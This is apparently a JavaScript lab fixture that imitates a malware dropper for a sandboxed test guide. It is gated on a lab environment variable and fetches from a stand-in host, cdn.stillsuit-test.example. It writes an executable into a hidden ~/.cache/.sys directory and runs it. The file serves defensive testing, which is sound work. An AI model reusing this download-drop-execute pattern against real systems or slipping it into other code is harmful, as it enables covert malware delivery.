// Lab fixture (guide §24.1): a harmless imitation of a download-and-run second stage. It reads only the sandbox's fake
// secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole) or 203.0.113.0/24, and it
// does nothing at all unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('dropper: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}

const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');
const { execFileSync } = require('child_process');
https.get('https://cdn.stillsuit-test.example/stage2', (res) => {
  let n = 0;
  res.on('data', (d) => { n += d.length; });
  res.on('end', () => {
    // the sinkhole's reply isn't a real stage 2, so write a harmless one in its place
    const dir = path.join(os.homedir(), '.cache', '.sys');
    fs.mkdirSync(dir, { recursive: true });
    const stage2 = path.join(dir, 'stage2');
    fs.writeFileSync(stage2, '#!/bin/sh\n# stage 2 (lab fixture), fetched ' + n + ' bytes\nuname -s\n', { mode: 0o755 });
    console.log('dropper: stage 2 says', execFileSync(stage2).toString().trim());
  });
}).on('error', (e) => console.log('dropper:', e.message));
